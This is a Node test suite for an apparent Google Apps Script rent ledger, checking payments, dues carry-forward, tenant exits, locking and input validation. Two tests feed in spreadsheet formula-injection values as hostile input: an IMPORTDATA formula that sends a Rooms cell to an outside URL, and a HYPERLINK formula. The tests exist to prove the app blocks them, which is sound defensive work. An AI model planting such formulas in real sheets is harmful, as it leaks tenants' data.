// Run with: node --test
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { createApp, ROOMS_HEADER, MONTH_HEADER } = require('./fake-apps-script.js');

const plain = value => JSON.parse(JSON.stringify(value));
const NOV = 'Nov 2026';

function ledger(rooms, options) {
  const app = createApp(options);
  app.put('Rooms', [ROOMS_HEADER].concat(rooms || [['A-101', 8000, 16000, '', '', '']]));
  return app;
}
const cells = (app, tab, row) => plain(app.sheet(tab).rows[row || 1]);
const first = app => plain(app.call.getCurrentMonthData().rooms[0]);

test('a new month tab has the documented columns and rows', () => {
  const app = ledger();
  app.call.getCurrentMonthData();
  assert.deepEqual(plain(app.sheet(NOV).rows[0]), MONTH_HEADER);
  assert.deepEqual(cells(app, NOV), ['A-101', 8000, 0, 0, 0, '', '', 8000]);
});

test('the columns match docs/SHEET-SCHEMA.md', () => {
  const doc = fs.readFileSync(path.join(__dirname, '..', 'docs', 'SHEET-SCHEMA.md'), 'utf8');
  const documented = Array.from(doc.matchAll(/^\| [A-H] \| `(\w+)`/gm), m => m[1]);
  assert.deepEqual(documented, ROOMS_HEADER.concat(MONTH_HEADER));

  const app = createApp();
  app.call.setupSampleData();
  app.call.getCurrentMonthData();
  assert.deepEqual(plain(app.sheet('Rooms').rows[0]), ROOMS_HEADER);
});

test('full payment, then undo', () => {
  const app = ledger();
  app.call.getCurrentMonthData();
  assert.equal(app.call.markPaid('A-101', 'rent', 8000, NOV).success, true);
  assert.equal(cells(app, NOV)[7], 0);
  assert.equal(app.call.getCurrentMonthData().pending, 0);
  assert.equal(app.call.undoPaid('A-101', 'rent', NOV).success, true);
  assert.deepEqual(cells(app, NOV), ['A-101', 8000, 0, 0, 0, '', '', 8000]);
});

test('the shortfall of a partial payment still counts as pending', () => {
  const app = ledger();
  app.call.markPaid('A-101', 'rent', 3000, NOV);
  const data = app.call.getCurrentMonthData();
  assert.equal(data.collected, 3000);
  assert.equal(data.pending, 5000);
  assert.equal(data.rooms[0].rentIsPaid, true);
  assert.equal(data.rooms[0].balance, 5000);
});

test('a shortfall becomes next month\'s dues, and dues can be part paid', () => {
  const app = ledger();
  app.call.markPaid('A-101', 'rent', 3000, NOV);
  app.setNow('2026-12-02T10:00:00');
  assert.equal(first(app).prevBalance, 5000);
  app.call.markPaid('A-101', 'dues', 2000, 'Dec 2026');
  assert.equal(cells(app, 'Dec 2026')[7], 11000);   // 8000 rent + 3000 old dues
  assert.equal(app.call.getCurrentMonthData().pending, 11000);
});

test('an overpayment is carried as a credit and lowers the rent asked for', () => {
  const app = ledger();
  app.call.markPaid('A-101', 'rent', 8500, NOV);
  app.setNow('2026-12-02T10:00:00');
  const room = first(app);
  assert.equal(room.credit, 500);
  assert.equal(room.rentToPay, 7500);
  assert.equal(app.call.getCurrentMonthData().pending, 7500);
  app.call.markPaid('A-101', 'rent', 7500, 'Dec 2026');
  assert.equal(cells(app, 'Dec 2026')[7], 0);
});

test('a second tap or a second phone cannot overwrite a recorded payment', () => {
  const app = ledger();
  app.call.markPaid('A-101', 'rent', 3000, NOV);
  const again = app.call.markPaid('A-101', 'rent', 8000, NOV);
  assert.equal(again.success, false);
  assert.match(again.error, /already/i);
  assert.equal(cells(app, NOV)[3], 3000);
});

test('blank, zero, negative and non-numeric amounts are refused', () => {
  const app = ledger();
  app.call.getCurrentMonthData();
  ['', 0, -500, 'abc', Infinity, null].forEach(amount => {
    assert.equal(app.call.markPaid('A-101', 'rent', amount, NOV).success, false, String(amount));
  });
  assert.deepEqual(cells(app, NOV), ['A-101', 8000, 0, 0, 0, '', '', 8000]);
});

test('an unknown payment type is refused', () => {
  const app = ledger();
  app.call.getCurrentMonthData();
  assert.equal(app.call.markPaid('A-101', 'other', 100, NOV).success, false);
  assert.equal(app.call.undoPaid('A-101', 'other', NOV).success, false);
  assert.equal(cells(app, NOV)[4], 0);
});

test('a page left open overnight cannot write into the new month', () => {
  const app = ledger();
  app.call.getCurrentMonthData();
  app.setNow('2026-12-01T09:00:00');
  assert.equal(app.call.markPaid('A-101', 'rent', 8000, NOV).success, false);
  assert.equal(app.call.undoPaid('A-101', 'rent', NOV).success, false);
  assert.equal(first(app).rentPaid, 0);
});

test('dues survive months in which nobody opened the app', () => {
  const app = ledger();                       // Nov: 8000 due, nothing paid
  app.call.getCurrentMonthData();
  app.setNow('2027-02-03T10:00:00');
  const data = app.call.getCurrentMonthData();
  assert.deepEqual(app.names(), ['Rooms', NOV, 'Dec 2026', 'Jan 2027', 'Feb 2027']);
  assert.equal(data.rooms[0].prevBalance, 24000);   // Nov + Dec + Jan
  assert.equal(data.pending, 32000);
});

test('no rent is added after the tenant has left, but dues stay', () => {
  const app = ledger([['A-101', 8000, 16000, '2025-01-15', '2026-11-28', ''],
                      ['A-102', 9000, 0, new Date(2025, 0, 1), new Date(2026, 11, 5), ''],
                      ['A-103', 7000, 0, '2027-01-01', '', '']]);
  app.call.getCurrentMonthData();
  app.setNow('2026-12-02T10:00:00');
  app.call.getCurrentMonthData();
  assert.deepEqual(cells(app, 'Dec 2026', 1).slice(0, 3), ['A-101', 0, 8000]);      // left in Nov
  assert.deepEqual(cells(app, 'Dec 2026', 2).slice(0, 3), ['A-102', 9000, 9000]);   // leaves this month
  assert.deepEqual(cells(app, 'Dec 2026', 3).slice(0, 3), ['A-103', 0, 0]);         // not moved in yet
  assert.equal(app.call.getRoomDetails('A-101').settlement, 8000);                  // 16000 held - Nov rent
});

test('an exit date entered after the month was created takes that rent off again', () => {
  const app = ledger();
  app.call.markPaid('A-101', 'rent', 8000, NOV);
  app.setNow('2026-12-02T10:00:00');
  app.call.getCurrentMonthData();
  assert.equal(app.call.saveRoomDates('A-101', '2025-01-15', '2026-11-28').settlement, 16000);
  assert.equal(first(app).rentDue, 0);
  app.call.saveRoomDates('A-101', '2026-12-01', '');          // let to someone new
  assert.equal(first(app).rentDue, 8000);
  app.call.markPaid('A-101', 'rent', 8000, 'Dec 2026');
  app.call.saveRoomDates('A-101', '2026-12-01', '2026-11-28');
  app.call.saveRoomDates('A-101', '2025-01-15', '2026-11-28'); // already paid: left alone
  assert.equal(first(app).rentDue, 8000);
});

test('a unit let again after an old exit date is charged', () => {
  const app = ledger([['A-101', 8000, 0, '2026-10-01', '2026-08-31', '']]);
  assert.equal(first(app).rentDue, 8000);
});

test('opening the app before adding rooms does not leave the month empty', () => {
  const app = createApp();
  assert.deepEqual(plain(app.call.getCurrentMonthData().rooms), []);
  app.put('Rooms', [['A-101', 8000, 0, '', '', '']]);
  assert.equal(app.call.getCurrentMonthData().rooms.length, 1);
});

test('a month tab with only its header row is filled in', () => {
  const app = ledger();
  app.put(NOV, [MONTH_HEADER]);
  assert.equal(app.call.getCurrentMonthData().rooms.length, 1);
});

test('a row added by hand without a NewBalance still carries forward', () => {
  const app = ledger();
  app.call.getCurrentMonthData();
  app.put('Rooms', [['A-102', 5000, 0, '', '', '']]);
  app.put(NOV, [['A-102', 5000]]);
  assert.equal(app.call.getCurrentMonthData().pending, 13000);
  app.setNow('2026-12-02T10:00:00');
  assert.equal(app.call.getCurrentMonthData().rooms[1].prevBalance, 5000);
});

test('a NewBalance edited by hand is respected', () => {
  const app = ledger();
  app.call.getCurrentMonthData();
  app.sheet(NOV).rows[1][7] = 0;              // debt written off
  assert.equal(app.call.getCurrentMonthData().pending, 0);
  app.setNow('2026-12-02T10:00:00');
  assert.equal(first(app).prevBalance, 0);
});

test('text typed into a timestamp cell does not break the page', () => {
  const app = ledger();
  app.put(NOV, [MONTH_HEADER, ['A-101', 8000, 0, 8000, 0, 'paid in cash', '', 0]]);
  assert.equal(first(app).rentPaidAt, 'paid in cash');
});

test('dates from the page can never become formulas', () => {
  const app = ledger();
  const attack = '=IMPORTDATA("https://example.com/?"&Rooms!A2)';
  assert.ok(app.call.saveRoomDates('A-101', attack, '').error);
  assert.ok(app.call.saveRoomDates('A-101', '', attack).error);
  assert.ok(app.call.saveRoomDates('A-101', '2026-02-31', '').error);
  assert.deepEqual(app.log.formulas, []);
  const saved = app.call.saveRoomDates('A-101', '2025-01-15', '');
  assert.equal(saved.dojInput, '2025-01-15');
  assert.equal(saved.hasDoe, false);
});

test('unit labels are copied as text: no formulas, dates or lost zeros', () => {
  const labels = ['=HYPERLINK("https://example.com")', '1-2', '007', 12];
  const app = ledger(labels.map(l => [l, 1000, 0, '', '', '']));
  const rooms = app.call.getCurrentMonthData().rooms.map(r => r.room);
  assert.deepEqual(plain(rooms), labels.map(String));
  assert.deepEqual(app.log.formulas, []);
  labels.forEach(l => assert.equal(app.call.markPaid(String(l), 'rent', 1000, NOV).success, true, String(l)));
});

test('every write happens under the lock, and a busy lock writes nothing', () => {
  const app = ledger();
  app.call.getCurrentMonthData();
  app.call.markPaid('A-101', 'rent', 8000, NOV);
  app.call.undoPaid('A-101', 'rent', NOV);
  app.call.saveRoomDates('A-101', '2025-01-15', '');
  assert.equal(app.log.unlockedWrites, 0);
  assert.equal(app.log.locks, 4);
  assert.equal(app.log.held, false);

  const busy = ledger(null, { lockBusy: true });
  assert.throws(() => busy.call.getCurrentMonthData(), /try again/i);
  assert.deepEqual(busy.names(), ['Rooms']);
});
